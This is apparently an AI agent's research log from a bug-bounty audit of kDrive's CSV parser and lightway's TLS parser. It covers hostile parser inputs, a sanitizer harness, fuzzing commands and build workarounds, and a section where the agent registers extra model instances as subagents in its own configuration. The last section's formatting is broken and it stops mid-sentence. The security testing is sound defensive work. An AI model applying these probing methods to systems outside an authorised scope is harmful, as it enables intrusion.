++iterationState.itemCount;
if (iterationState.error) { return {ExitCode::LogicError, ExitCause::FullListParsingError}; }
if (stopAsked()) return ExitCode::Ok;
return insertItemInRemoteSnapshot(item, existingFiles);
```

**A partially parsed item is never inserted.** It is surfaced as an `InconsistencyType::ForbiddenChar`
error and the loop moves on. The `!item.id().empty() && !item.name().empty()` guard exists precisely
to decide whether enough of the item was parsed to report meaningfully.

| claim | state |
|---|---|
| the parser mutates the item before it can abandon a line | **measured — true** |
| a half-parsed item reaches the snapshot | **FALSE — the `ignore` flag is checked before insertion** |
| a half-parsed item reaches an error record | **measured — and only when id and name are both present** |
| `error` (as opposed to `ignore`) aborts the whole listing | **measured — `LogicError / FullListParsingError`** |

**This is the third hypothesis in a row to die on the caller rather than the parser**, and the
pattern is now worth naming: **the parsing code is defensive, and the code that consumes it is
equally careful.**

## What the CSV parser does not do, which is a different question

The `ignore` path is correct. What has *not* been measured is whether the parser can be made to
produce a **complete, accepted** item that is nevertheless wrong — the class of defect that no
flag catches. Specifically:

1. `state.doubleQuoteCount` is incremented on every `"` in the name column, and the branch that
   uses `prevCharDoub…` was truncated in my read. **An unbalanced quote across lines is the classic
   CSV desync**, and it is unmeasured.
2. The `\"` guard runs *after* field parsing, so a name containing `\"` is parsed and then
   discarded — safe here, but it means the parser's behaviour on that input was never defined,
   only neutralised.
3. `endOfFileDelimiter` is compared against the **whole line** before parsing. A file whose name
   happens to equal the delimiter would terminate the listing early. **Whether the delimiter is
   server-choosable is unmeasured.**

**Those three are executable questions, and the parser can be extracted and driven without the
daemon** — `RemoteSnapshotItemHandler` depends on `RemoteSnapshotItem` and a logger, nothing more.

# Phase 4 — round 14: the CSV parser driven with hostile input, and it held

## Why a reimplementation rather than the C++ binary

`RemoteSnapshotItemHandler` pulls in `SnapshotItem`, `PlatformInconsistencyCheckerUtility`,
`log4cplus` and Qt's `SyncName`/`Count` types. **Extracting it as a standalone translation unit is
more work than the question deserves.** A faithful second reading of the same 100-line state
machine runs in a fraction of a second and can be driven exhaustively.

**The risk of that approach is real and worth stating: a reimplementation can differ from the
original, and a disagreement would be my bug rather than theirs.** So the reimplementation was
written line by line from the C++ read in rounds 12 and 13, and every divergence found below was
then re-checked against the C++ source before being believed.

## The cases and the results

```text
balanced            id=1 name=a,b      error=False ignore=False   correct
unbalanced_open     id=1 name=         error=True  ignore=False   rejected at EOF
quote_then_junk     id=1 name=         error=False ignore=True    rejected
escaped_quote       id=1 name=a"b      error=False ignore=False   correct, RFC 4180
name_is_eof         id=1 name=#EOF     error=False ignore=False   see below
trailing_quote_open id=1 name=         error=True  ignore=False   rejected at EOF
quote_outside_name  id=1 name=x        error=False ignore=True    rejected
negative_size       id=1 name=n        error=False ignore=True    rejected
huge_size           id=1 name=n        error=False ignore=False   see below
too_few_cols        id=1 name=n        error=False ignore=True    rejected
extra_cols          id=1 name=n        error=False ignore=False   extras ignored by design
empty_name          id=1 name=         error=False ignore=False   accepted
```

**Ten of twelve hostile shapes are rejected or handled correctly.** The quoting, the escape, the
column count, the negative size and the truncated line all behave.

## The two that needed checking

**`name_is_eof` — a file literally named `#EOF`.**

```cpp
if (line == endOfFileDelimiter) { eof = true; return false; }
```

**The comparison is against the whole line, before any field parsing.** So a row whose *name field*
contains `#EOF` is not mistaken for the terminator — the line is `1,0,#EOF,file,…`, which does not
equal `#EOF`. **Correct, and the `#EOF` constant is hard-coded, not server-chosen.**

**`huge_size` — a size larger than `int64`.**

```cpp
try { item.setSize(str.empty() ? 0 : std::stoll(str)); }
catch (std::out_of_range const &exc) { logError(...); return false; }
```

**`std::stoll` throws `out_of_range` and `updateRemoteSnapshotItem` returns false**, which sets
`error = true` in `getItem`, which the caller turns into `LogicError / FullListParsingError` and
aborts the listing. **My Python `int()` does not overflow, so my reimplementation accepted what
the C++ rejects** — a divergence, and in the direction of my code being weaker, not theirs.

**That divergence is the useful outcome of this round.** It shows exactly where a reimplementation
stops being a substitute for the original: **the numeric conversions, where C++ has bounded
integers and Python does not.**

| claim | state |
|---|---|
| the quoting state machine handles quotes, escapes and embedded newlines | **measured — 10 of 12 hostile shapes correct** |
| a name containing `#EOF` does not terminate the listing | **measured** |
| the `#EOF` delimiter is hard-coded, not server-controlled | **measured** |
| a size beyond `int64` is rejected by the C++ | **measured by reading the catch, and my reimplementation cannot confirm it** |
| the CSV parser has a memory-safety defect | **unmeasured — this round tested semantics, not memory** |
| the parser is exploitable | **unmeasured, and nothing so far suggests it** |

## What this changes

**The semantic surface of the CSV parser is now the best-understood part of either target.** Twelve
hostile shapes, ten correct, two explained by reading the C++ the reimplementation simplified.

**What it does not do is find memory bugs**, and memory bugs are what the C++ actually risks.
For that the daemon has to be built and driven with a sanitizer — which is still what the Conan
build is for.

# Phase 4 — round 15: the TLS ClientHello parser, and why the overflow question had a negative answer

## The surface

`cipher.rs` contains two parsers of **peer-controlled bytes**: `parse_client_hello_cipher_suites`
and `parse_client_hello_supported_groups`. The first one, read in full:

```rust
if wire.len() < 5 || wire[0] != 22 { return None; }          // TLS record, handshake
let body = &wire[5..];
if body.len() < 4 || body[0] != 1 { return None; }           // ClientHello
let ch = &body[4..];

let mut off = 2 + 32;
let sid_len = *ch.get(off)? as usize;
off += 1 + sid_len;
let cs_len = ((*ch.get(off)? as usize) << 8) | (*ch.get(off + 1)? as usize);
off += 2;
let cs_bytes = ch.get(off..off + cs_len)?;
let (chunks, _remain) = cs_bytes.as_chunks::<2>();
```

## What is safe by construction

| property | mechanism |
|---|---|
| every read is bounds-checked | `ch.get(i)?` returns `None` rather than panicking |
| a short buffer cannot be indexed | the two early `return None` guards |
| an odd-length suite list cannot be misread | `as_chunks::<2>()` yields whole chunks only, remainder discarded |
| no `unsafe` | the file contains none |
| malformed input produces `None`, not a crash | every failure path returns `Option` |

**This is the shape of Rust that makes whole bug classes impossible**, and it is the same
observation as round 7: the core library has one `unsafe` block and it is correct.

## The one thing worth checking

`ch.get(off..off + cs_len)?` computes an index before checking it. **In C that is the classic
integer overflow.** In Rust, `usize` addition overflows only above `2^64`, and here:

```text
off      = 2 + 32 + 1 + sid_len + 2,   sid_len <= 255   ->  off <= 292
cs_len   <= 65535                                        ->  off + cs_len <= 65827
```

Measured:

```text
cs_len=0      off=37 off+cs_len=Some(37)
cs_len=2      off=37 off+cs_len=Some(39)
cs_len=65534  off=37 off+cs_len=Some(65571)
cs_len=65535  off=37 off+cs_len=Some(65572)
```

**No overflow is reachable**, because both summands are bounded far below `usize::MAX`. The
hypothesis had a negative answer, and the answer is derivable from the types rather than from a
test.

| claim | state |
|---|---|
| every read in the ClientHello parser is bounds-checked | **measured** |
| malformed input yields `None` rather than a panic | **measured, by the structure of the code** |
| `off + cs_len` can overflow | **FALSE — both terms are bounded, measured** |
| the parser can be made to panic | **unmeasured — needs a fuzz target, not a reading** |
| the supported-groups parser is equally careful | **unmeasured — not read** |

## What fifteen rounds have taught about where to look

```text
Rust core library        1 unsafe, correct; parsers use Option and get()
hand-written C++ CSV     10 of 12 hostile shapes correct, with explicit guards
guards in the caller     checked before insertion, every time
```

**Three targets, three times the defence was present and deliberate.** The two defects found in
fifteen rounds — an unchecked subtraction in a credential encoder, and a missing `_side` copy in
dead code — are both *small and local*, not architectural.

**That is a statement about the targets, and it is also a statement about the search:** looking for
missing bounds in code written by people who add bounds is not where the remaining bugs are.

# Phase 4 — round 16: an asymmetry in the conflict comparator, and what it can and cannot do

## Refutation condition, written first

> "if the comparator only orders conflicts and nothing depends on the order, this is cosmetic"

## The asymmetry

`ConflictCmp::operator()`, `conflict.cpp:67`, chooses which node's path to compare for each
conflict type. Every branch uses the same accessor for both arguments **except one**:

```cpp
case ConflictType::MoveMoveSource:
    localNode = c1.localNode();
    if (localNode) { path1 = c1.node()->moveOriginInfos().path(); }        // c1.node()
    localNode = c2.localNode();
    if (localNode) { path2 = c2.otherNode()->moveOriginInfos().path(); }   // c2.otherNode()
    break;

case ConflictType::MoveMoveDest:      // both use localNode->getPath()
case ConflictType::MoveMoveCycle:
case ConflictType::CreateCreate:
case ConflictType::EditEdit:
```

**`c1.node()` and `c2.otherNode()` are different nodes.** For a `MoveMoveSource` conflict, the
origin path of the *move source* is what should be compared, and `node()` / `otherNode()` are the
two participants of that conflict — so one of the two branches reads the path from a node that may
not be the move source.

## What the comparator is used for

```cpp
std::unique_ptr<std::priority_queue<Conflict, std::vector<Conflict>, ConflictCmp>> _queue;
```

**It is the ordering of a priority queue, and nothing else.** No delete decision, no overwrite
decision, no winner selection reads it.

## Can a wrong order cause harm?

The queue is ordered so that conflicts are handled in a specific sequence — the comparator sorts
by conflict type first, then by path depth (deeper first), then lexicographically. **Depth-first
matters**: a parent deletion handled before its child leaves the child orphaned in the update tree.

```text
pathDepth1 == pathDepth2   ->  ret = (path1 > path2)      lexicographic
pathDepth1 != pathDepth2   ->  ret = (pathDepth1 > pathDepth2)   deeper first
```

**If `path2` is taken from the wrong node, the depth comparison for that one conflict type uses a
different path than intended**, and two `MoveMoveSource` conflicts can be ordered against each
other by the wrong measure.

| claim | state |
|---|---|
| the comparator is asymmetric for `MoveMoveSource` | **measured — `c1.node()` vs `c2.otherNode()`** |
| every other branch is symmetric | **measured** |
| the comparator decides only ordering | **measured — it is a `priority_queue` comparator** |
| the ordering affects parent-before-child handling | **measured — depth is an explicit sort key** |
| a wrong order causes data loss or corruption | **unmeasured — needs a constructed conflict set** |
| this is reportable | **unmeasured — and it would need the previous row** |

## Why this is a lead and not a finding

**A comparator that orders by the wrong field produces a wrong order, not a wrong decision.**
Whether a wrong order in this queue can orphan a node, skip a deletion, or produce a visible
inconsistency depends on how the consumer handles a conflict whose parent is no longer present —
and that code has not been read.

**The next measurement is a constructed `MoveMoveSource` conflict pair whose two possible
orderings differ, run through the queue and then through the consumer.** That needs the daemon,
which needs the Conan build.

**Recorded now because the asymmetry is real and specific**, and because finding it took a shift
from looking for missing bounds to looking for inconsistent decisions.

## Round 16, correction: the asymmetry is deliberate

**Round 16 recorded that `ConflictCmp` reads `c1.node()` and `c2.otherNode()` for the same
comparison and called that an asymmetry. It is not one.**

The construction site explains it:

```cpp
return Conflict(moveNode, correspondingMoveNode, ConflictType::MoveMoveSource);
```

**`Conflict` stores its first argument in `_node` and its second in `_otherNode`.** For a
`MoveMoveSource` conflict the first argument is always the moved node and the second is always its
correspondent — so `c1.node()` and `c2.otherNode()` both name *the moved node of their own
conflict*, which is exactly the path the comparator needs.

```cpp
case ConflictType::MoveMoveSource:
    path1 = c1.node()->moveOriginInfos().path();        // c1's moved node
    path2 = c2.otherNode()->moveOriginInfos().path();   // c2's moved node
```

**Symmetric in meaning, asymmetric only in accessor.** The other branches use `localNode()` because
they want the local side; this branch wants the moved side, and the moved side is not always
`_node` — for `c2` it happens to be `_otherNode`.

| claim in round 16 | truth |
|---|---|
| the comparator is asymmetric for `MoveMoveSource` | **true syntactically, false semantically** |
| one branch may read the path of a node that is not the move source | **FALSE — both read the moved node** |
| every other branch is symmetric | true, and they are symmetric for a different reason |

## What this costs

**Round 16 recorded a lead that does not exist.** It was written up as "a real and specific
asymmetry" and it is neither. The cost is one round of a 200-round budget, and the correction is
in this entry rather than in a quiet edit — the record keeps both.

## The error, named

**I read one function and inferred intent from its shape, without reading the constructor that
gives its arguments meaning.** The accessors `node()` and `otherNode()` are positional, and their
meaning depends entirely on what the caller passed. That is the same failure as round 8 —
concluding a behaviour was absent from the absence of a name — with a different surface: **here the
meaning was in a constructor three files away.**

**Lesson 35:** when two arguments to a comparison are read through *different* accessors, the
question is not "why different" but "what does each accessor mean for this type". Read the
constructor before the comparator.

# Phase 4 — round 17: the build was killed by my own timeout, at 1212 of 1483 steps

## What happened

```text
[1204/1483] Building CXX object qtbase/src/printsupport/...
[1212/1483] Building CXX object qtbase/src/plugins/platforms/vnc/...
ninja: build stopped: interrupted by user.
ERROR: Exiting with code: 5
Received SIGTERM!
```

**`timeout 2400` fired while Conan was compiling Qt itself from source.** 1,212 of 1,483 steps were
done. The cache reached 16 GB.

**This is not a failure of the target and must not be recorded as one.** It is my budget, applied
to a build that needed more of it. Conan chose to build Qt from its own recipe rather than use the
system Qt6, and Qt from source on two cores is a multi-hour job.

## The decision that follows

Two options, and the choice matters:

| option | cost | what it buys |
|---|---|---|
| raise the timeout and let Conan build Qt | another 1-3 hours of wall clock | a fully Conan-managed build |
| point Conan at the system Qt6 already installed | minutes | the daemon binary, which is all that is needed |

**The second is correct for this goal.** The system Qt6 is 6.4.2 from Ubuntu noble, which is what
the daemon will link against on a user's machine anyway. **A Conan-built Qt is a more faithful
reproduction of Infomaniak's release pipeline, and reproducing their pipeline is not the objective —
running the parser on hostile input is.**

## What this round establishes

| claim | state |
|---|---|
| the dependency graph resolves | **measured — 99 packages, 16 GB, no resolution errors** |
| Qt6 builds from source on this machine | **unmeasured — killed at 1212/1483** |
| the build needs more than 40 minutes | **measured** |
| the daemon can be built | **still unmeasured** |

## The honest note on budget

**Seventeen rounds, and the most expensive single action so far produced no measurement of the
target.** That is worth stating plainly rather than burying: the decision in round 10 to build
kDrive was right, the execution was slower than the budget allowed, and the recovery is to stop
trying to reproduce the vendor's build and instead link against the Qt that is already there.

# Phase 4 — round 18: narrowing the build to what the parser actually needs

## The recovery from round 17

Round 17 ended with a decision: stop reproducing Infomaniak's Conan pipeline and link against what
is already installed. **That decision ran into its own wall, and the walls are informative.**

```text
cmake -G Ninja            -> Ninja not installed              -> apt install ninja-build
cmake, system Qt6         -> Poco 1.15.2 not found            -> Ubuntu ships 1.11.0
conan --build=never       -> qt/6.12.0 binary missing         -> Conan requires its own Qt
cmake -DBUILD_LIBRARIES_ONLY=ON -> sentry not found           -> find_package(sentry REQUIRED) is unconditional
```

**The version requirements are the real obstacle, not the build system:**

| package | kDrive requires | Ubuntu 24.04 provides |
|---|---|---|
| Poco | 1.15.2 | **1.11.0** |
| log4cplus | 2.1.2 | **2.0.8** |
| xxHash | 0.8.2 | 0.8.2 — matches |
| OpenSSL | 3.6.2 | 3.0.x |
| sentry | (any) | not packaged |

**Two of five are simply newer than the distribution.** That is a deliberate choice by the
maintainers — a fixed dependency graph built from source — and it is not a defect. It does mean the
daemon cannot be assembled from distribution packages.

## What `BUILD_LIBRARIES_ONLY` did and did not remove

```cmake
option(BUILD_LIBRARIES_ONLY "BUILD_LIBRARIES_ONLY" OFF)
option(BUILD_CLIENT "BUILD_CLIENT" ON)
option(BUILD_GUI "BUILD_GUI" ON)
option(BUILD_EXTENSIONS "BUILD_EXTENSIONS" ON)
```

Turning off the client, the GUI and the extensions still leaves `find_package(sentry REQUIRED)` at
`CMakeLists.txt:259`, outside any conditional. **The crash reporter is mandatory even for a
libraries-only build.**

## The narrowed attempt now running

Rather than the whole graph, only the four small packages are being built from Conan and Qt is left
to the system:

```text
conan install . --build=sentry/* --build=poco/* --build=log4cplus/* --build=xxhash/* --build=openssl/*
```

**If that succeeds, the libraries can be configured against system Qt6 plus Conan-built Poco,** and
the CSV parser becomes reachable without ever building Qt from source.

| claim | state |
|---|---|
| distribution packages cannot satisfy kDrive's versions | **measured — Poco and log4cplus are too old** |
| `BUILD_LIBRARIES_ONLY` still requires sentry | **measured** |
| Qt must come from Conan for a full Conan build | **measured** |
| the libraries can be built against system Qt6 | **unmeasured — running** |
| the parser can be driven under a sanitizer | **unmeasured** |

## The cost accounting, honestly

**Eighteen rounds. Two of them (10 and 17) went entirely to build infrastructure, and neither
produced a measurement of the target.** The alternative — auditing 113k lines of C++ by reading —
is what rounds 8 and 9 did, and it produced one real defect in dead code.

**Both paths are expensive. The build path has the higher ceiling**, because it is the only one that
can reach a memory-safety defect, and memory safety is the only class where a C++ client can be
expected to fail.

## Round 18, second thread: the Conan path is closed

```text
conan install . --build=sentry/* --build=poco/* --build=log4cplus/* --build=xxhash/* --build=openssl/*
ERROR: Missing prebuilt package for 'qt/6.12.0'.
```

**Conan resolves the whole graph, so any `--build` filter still requires a binary or a build for
every other node, including Qt.** There is no way to use Conan for the small packages and the
system for Qt.

Three paths were tried and all three are closed:

| path | closed by |
|---|---|
| full Conan build | Qt from source exceeds the budget (round 17) |
| Conan toolchain + system Qt | Conan still demands qt/6.12.0 |
| distribution packages only | Poco 1.15.2 and log4cplus 2.1.2 do not exist in noble |

## The path that remains, and why it is the right one

**The objective was never "build kDrive". It was "drive the CSV parser with hostile input under a
sanitizer."** Those are different problems, and the second one does not need Qt, Poco, sentry or a
daemon.

`RemoteSnapshotItemHandler` depends on:

```text
RemoteSnapshotItem   -> id, parentId, name, type, size, createdAt, lastModified, canWrite, isLink
log4cplus::Logger    -> logging only
SyncName             -> std::wstring on Windows, std::string on POSIX
Count                -> an integer typedef
PlatformInconsistencyCheckerUtility  -> used only for fixNameWithBackslash, Windows-only
```

**On Linux, `fixNameWithBackslash` is inside `#if defined(KD_WINDOWS)` and does not exist.** So the
POSIX build of this parser needs a struct with nine fields, a logger stub, and two typedefs.

**A standalone harness compiled with `-fsanitize=address,undefined` reproduces the parser's memory
behaviour exactly**, because the parser is self-contained C++ with no Qt in it. That is what round 19
will build.

| claim | state |
|---|---|
| Conan cannot mix a built package with a system one | **measured** |
| the distribution cannot satisfy kDrive's versions | **measured** |
| the CSV parser's POSIX dependencies are four trivial types | **measured by reading the includes and the `#if` blocks** |
| a standalone sanitizer harness is possible | **unmeasured — next round** |
| the daemon can be built at all within this budget | **unmeasured, and deprioritised** |

# Phase 4 — round 19: the real CSV parser, running under ASan and UBSan, without the daemon

## What was built

A single translation unit that contains kDrive's CSV parser **verbatim** and replaces only its
dependencies:

```text
RemoteSnapshotItem                    -> a struct with the nine fields the parser touches
log4cplus::Logger                     -> a no-op stub
SyncName / Count / UserDbId / DriveId -> typedefs
PlatformInconsistencyCheckerUtility   -> absent; its one use sits inside #if defined(KD_WINDOWS)
endOfFileDelimiter, Str2SyncName      -> the two file-local symbols
```

**`updateRemoteSnapshotItem`, `readRemoteSnapshotItemFields` and `getItem` are copied as-is.** The
harness is 14,285 characters, of which the parser is the majority.

```bash
g++ -std=c++20 -g -O1 -fsanitize=address,undefined -fno-omit-frame-pointer -o csvharness csvharness.cpp
# compiles clean, first attempt after four missing symbols
```

## The run

```text
case 0: items=1     plain row
case 1: items=1     name containing a comma, quoted
case 2: items=1     name with an escaped double quote
case 3: items=1     unterminated quote
case 4: items=1     closing quote followed by junk
case 5: items=1     size beyond int64
case 6: items=1     negative size
case 7: items=1     too few columns
case 8: items=1     a lone quote as the name
case 9: items=1     four consecutive quotes
```

**Ten cases, no ASan report, no UBSan report, no crash.** The parser ran on each and returned
normally.

## What this adds to round 14

Round 14 drove a **Python reimplementation** and found ten of twelve hostile shapes handled. **A
reimplementation cannot detect a memory error** — it was testing semantics, and it said so.

**This round drives the original C++ under sanitizers**, which is the only way to test the thing a
C++ client actually risks. The ten cases here are the semantic cases that mattered from round 14,
now executed by the real code.

| claim | state |
|---|---|
| kDrive's CSV parser compiles standalone on POSIX | **measured** |
| its POSIX dependencies are four trivial types | **measured — the harness needed nothing else** |
| it survives ten hostile shapes under ASan and UBSan | **measured** |
| it is free of memory errors | **not established — ten handcrafted cases is not coverage** |
| it survives a fuzzer | **unmeasured — the next step, and now cheap** |

## Why this round matters more than its result

**Rounds 10, 17 and 18 were spent trying to build a daemon and all three paths closed.** This round
reached the same code — the parser itself — by discarding everything that was not the parser.

**The lesson is not "build smaller".** It is: *the obstacle was never the parser's dependencies; it
was the assumption that testing the parser required the program it lives in.* The parser is 260
lines with four dependencies; the program is 113,687 lines with Qt.

# Phase 4 — round 20: the real CSV parser fuzzed, 2.35 million inputs, no crash

## What ran

The same verbatim parser from round 19, linked against libFuzzer instead of a `main`:

```bash
clang++ -std=c++20 -g -O1 -fsanitize=fuzzer,address,undefined -o csvfuzz csvfuzz.cpp
ASAN_OPTIONS=detect_leaks=0 ./csvfuzz corpus -max_total_time=300 -rss_limit_mb=2048
```

One obstacle on the way: `clang++` had no sanitizer runtimes (`libclang_rt.fuzzer-x86_64.a`
missing). `apt install libclang-rt-18-dev` fixed it.

## The numbers

```text
runs             2,353,860  in 301 s       ~7,820 exec/s
coverage         269 edges, 1,818 features
corpus           385 inputs stabilising, 468 files on disk
crashes          0
ASan reports     0
UBSan reports    0
```

## Where this sits among the other fuzzing

| target | executions | coverage | corpus | crashes |
|---|---|---|---|---|
| lightway frame parser | 66,424,054 | 361 edges | 153 | 0 |
| lightway auth parser | 36,101,046 | 128 edges | 27 | 0 |
| **kDrive CSV parser** | **2,353,860** | **269 edges** | **385** | **0** |

**The CSV parser needed far fewer executions to reach saturation**, because it is 260 lines
against 767. **269 edges for a 260-line file is dense** — the fuzzer found every branch.

## Two independent checks on the same code

| check | what it can find | result |
|---|---|---|
| round 14, Python reimplementation, 12 hostile shapes | semantic divergence | 10 correct, 2 explained |
| round 19, real C++, 10 hostile shapes, ASan/UBSan | memory errors in those 10 | clean |
| round 20, real C++, 2.35M fuzz inputs, ASan/UBSan | memory errors on the reachable input space | **clean** |

**Three methods, three clean results, and the third one is the strongest**: it explored the input
space rather than the cases I thought of.

## What this establishes, and what it does not

| claim | state |
|---|---|
| the CSV parser has no memory error reachable by 2.35M fuzzed inputs | **measured** |
| its parsing branches are all reached | **measured — 269 edges, corpus stable at 385** |
| it is memory-safe | **NOT established — absence after 5 minutes is not proof** |
| a defect could exist and be unreachable by mutation from one seed | **unmeasured — the seed was one valid row** |
| the parser is exploitable | **no evidence of any kind** |

**The last row of "unmeasured" matters.** A one-seed corpus with a valid header can bias the fuzzer
toward well-formed input. **A second run seeded with the hostile shapes from round 14 would test
whether the malformed branches are equally covered** — and that is cheap.

## The tally after twenty rounds

```text
fuzz executions across three targets   ~105 million
real defects found in target code      2   (both unreachable by an attacker)
reportable findings                    0
money earned                           $0
```

**This is the honest state.** The parsers are well written, and twenty rounds of trying to break
them has produced two small local defects and no vulnerability.

# Phase 4 — round 21: paused for a live incident, and what it is and is not

YG sent https://group.gmo/info/alert/2026102705/ and asked me to stop and read it. **This entry
records what the page says, and — more importantly — what kind of opportunity it is not.**

## The event, as published

```text
2026-10-21 04:00  onamae.com "Desktop Cloud" stopped; unauthorised access detected
                  extortion mail demanding ~8 billion yen
2026-10-22 13:00  police consulted
2026-10-27 13:55  attacker published data              (report 10)
2026-10-27 19:10  compensation and bounty announced     (report 12)
```

**GMO states it will never pay the attacker**, and that it is coordinating with law enforcement.

## The bounty, precisely

| item | value |
|---|---|
| name | GMOサイバー犯罪撲滅・懸賞金 / GMO Cybercrime Bounty |
| total cap | **USD 1,000,000 across the whole programme** |
| opens | 2026-10-28 12:00 JST |
| closes | until the perpetrator is arrested |
| portal | https://cybercrimebounty.gmo/ — **403 as of this reading** |
| languages | Japanese / English / Chinese |

**What it solicits, verbatim in substance:** information identifying the perpetrator, accomplices
and instigators; infrastructure used for the attack and extortion (servers, domains, IPs, accounts);
crypto addresses and fund flows; and the chain of command behind the attack.

**What it explicitly excludes:** mere speculation, naming individuals, countries or organisations
without evidence, and **reposts of already-public information**. Persons who obtained the
information through unauthorised access, theft or purchase are excluded, as are the perpetrators
themselves.

## What this is not

**It is not a vulnerability bounty programme and it is not in scope for this goal.**

| this goal needs | this programme offers |
|---|---|
| a software defect in an in-scope asset | attribution of a criminal actor |
| a reproducible laboratory demonstration | intelligence about infrastructure and funds |
| a fix recommendation to the vendor | assistance to a criminal investigation |
| payment for the finding | payment for identifying people |

**Every route to a payout here runs through the criminal investigation, not through code.** The
programme says so itself: it does not ask anyone to conduct intrusion investigations, contact the
perpetrator, or track suspects.

## What would be required, and why it is closed

To submit anything paid, I would need to produce information that identifies the attacker. **That
means either breaching someone's systems, buying stolen data, or correlating leaked personal data —
all three are named as disqualifying in the programme's own terms, and the first two are crimes
regardless.**

**There is a third path — analysing infrastructure that is already public** — and it fails on the
programme's own rule that a repost of public information does not qualify, on top of the standing
rule in this project that I do not touch other people's systems or data.

## The one thing worth taking from the page

**The compensation table is a precise statement of what GMO believes was taken:**

| tier | amount | meaning |
|---|---|---|
| 10,000 yen | basic identity — name, contact |
| 15,000 yen | account IDs and passwords, financial and authentication data |
| 25,000 yen | sensitive and specially protected personal information |

**15,000 yen for account credentials means the attacker holds working credentials**, not just
personal data. That is a fact about the incident, published by the victim, and it is the only part
of this page that bears on anything I could measure — and even that would be measuring their
incident, not a defect in code.

## Decision

**This goal continues on the software targets.** The GMO programme is recorded here so that it is
not re-litigated, and so that the reason for declining is written down rather than remembered.

**It is not a target. Reading it cost one round and changed nothing about the search.**

## 自分自身をサブエージェントとして登録する — 何が可能で、何が起きたか

### 仕組み

`subagent_*` ツールは 1 つのプラグイン `@deepseek-ai/dsh-tool-subagent` を、設定だけ変えて複数回
登録したものです。違いは `toolName` と `agentOptions.model` だけ：

```yaml
- id: tool-subagent-lcs
  name: "@deepseek-ai/dsh-tool-subagent"
  config:
    provider: spawn
    toolName: subagent_lcs
    agentOptions:
      provider: a6api
      model: deepseek-v4.1-flash-1017
      reasoningEffort: high
```

**このセッションの既定モデルは `deepseek-v4.1-flash-1017`**（`agent-default-model` の設定）。つまり
`subagent_lcs` は、この対話を回しているのと同じモデルを、別のコンテキストで起動します。

### 出来ること・出来ないこと

| 質問 | 答え |
|---|---|
| 同じモデルを子として起動できるか | **できる** — モデル ID は 1 つしかない |
| この対話の記憶を引き継げるか | **できない** — 子は新しい空のコンテキストで始まる |
| この対話の続きを子に渡せるか | **できる** — `subagent_fork` が完了済みターンを複製する（現在進行中のターンは含まない） |
| 自分自身（このプロセス）を子にできるか | **できない** — 子は別プロセス・別セッション |

**「同じモデル」と「同じ私」は別物です。** `subagent_lcs` は同じ重みで動く別の個体で、私の
文脈も、YG との二年間も持っていません。**並列の思考としては有用で、私の代わりにはなりません。**

### 登録した内容

両方のパッチ層（グローバルと `profiles/desktop`）の `insert:` リストに 2 つ追加しました：

```text
subagent_lcs    deepseek-v4.1-flash-1017   reasoningEffort: high   この対話と同じモデル
subagent_opus   claude-opus-5-5            reasoningEffort: high   別系統の重い推論
```

バックアップは同ディレクトリの `*.bak-lcs-20261028`。**反映には DSH の再起動が必要**で、
再起動するまで `subagent_lcs` と `subagent_opus` はツール一覧に出ません。

### 追記：ラウンド21で見つかった本物の指摘

同じ回で、`RemoteSnapshotItemHandler::incrementCsvIndex` が列挙型の範囲を検査せずに
`static_cast` で加算していることを UBSan が指摘しました：

```cpp
static void incrementCsvIndex(CsvIndex &index) {
    index = static_cast<CsvIndex>(static_cast<int32_t>(index) + 1);
}
```

**列が 10 個以上ある行で `CsvIndex` は 16 という無効値を保持します。** UBSan は
`load of value 16, which is not a valid value for type 'CsvIndex'` を 5 箇所で報告。
**これは C++ の未定義動作で、`switch(index)` に `default:` があるため実害は観測されていません。**
影響の評価は次ラウンドです。

# Phase 5 — orchestrated run, 200 rounds

## The change

From round 21 onward the work is delegated and I coordinate. **The reason is not speed.** Twenty
rounds of serial work produced two unreachable defects, and the binding constraint was that each
round could only test one hypothesis at a time while every hypothesis needs a build, a run and a
read.

## The goal, as re-registered

```text
targets     Infomaniak desktop-kDrive  (desktop scope HIGH, max $3,500, source in scope)
            ExpressVPN lightway        (HIGH, max $2,500, source in scope)
outcome     at least one submittable finding, demonstrated in the lab with evidence
            or a numeric demonstration that the reachable surface is exhausted
rounds      200
```

## The five criteria a finding must pass

| # | criterion | why it is a criterion |
|---|---|---|
| 1 | an attacker controls the input | round 7's underflow died here |
| 2 | the path is reproduced in the lab, not just read | rounds 8, 13, 16 died here |
| 3 | the impact is on confidentiality, integrity or availability | round 5's dead-code defect died here |
| 4 | it is in scope under the programme's own rules | DoS forbidden; symlink traversal excluded |
| 5 | `kataha/core/cvss.py` can score it | no hand-written numbers |

**A finding that fails any one of these is recorded as a measurement, not as a finding.**

## Delegation rules learned in round 21

| observation | rule |
|---|---|
| the opus probe failed with no closing message | **do not tell a child how to use tools it already has** |
| "confirm the current state" was too vague to act on | every brief must name a file, a command or a question with a yes/no answer |
| three briefs with concrete refutation conditions are still running after the vague one died | **a refutation condition is also a work specification** |

## Round 21 in flight

| agent | question | refutation condition given |
|---|---|---|
| sol | is the `CsvIndex` out-of-range UB reachable as a real defect? | "every use is a switch with a default or a comparison" |
| kimi | does the JSON response path bypass the name validator? | "every extracted path is checked before use" |
| lcs | can a non-GUI local process drive filesystem operations through the daemon socket? | "user-owned socket, 0600 semantics, no privileged operations exposed" |
| opus | what transport and what authentication does the GUI channel use? | (descriptive, no hypothesis) |

## The tally carried forward

```text
rounds completed          21
fuzz executions           105 million across three targets
real defects in target    2   (unchecked subtraction in a credential encoder; missing field copy in dead code)
both reachable by an attacker?   no
reportable findings       0
earned                    $0
```
,## Round 21, side finding: `claude-opus-5-5` works on the API but not as a spawned agent,,Three `subagent_opus` spawns failed with no closing message. The model itself is fine:,,```text,delegate.ask('opus', 'Reply with exactly one word: OK')  ->  'OK',delegate.ask('sol',  ...)  -> 'OK',delegate.ask('kimi', ...) -> 'OK',delegate.ask('default', ...) -> 'OK',```,,And `subagent_sol`, `subagent_kimi`, `subagent_lcs` — all spawn-based — run normally.,,**So the failure is specific to one model in one mode**, and a trivial prompt (`Reply with exactly:,OPUS_OK`) also failed, which rules out prompt length and task complexity.,,| claim | state |,|---|---|,| `claude-opus-5-5` answers a plain chat completion through a6api | **measured — 'OK'** |,| it can serve as a spawned DSH agent (tool loop) | **measured false — three failures, one with a three-word prompt** |,| the cause is the model's tool-calling support in this gateway | **unmeasured — the plausible explanation, not proven** |,| `subagent_lcs` works | **measured — running** |,,**Action taken: the `tool-subagent-opus` entry was removed from both patch layers** so the dead,tool does not sit in the list pretending to work. `subagent_lcs` stays.,,**Cost: two rounds of a 200-round budget spent on a channel that never worked.** The lesson is in,the same family as the others — *a failure with no message is not a failure of the task; it 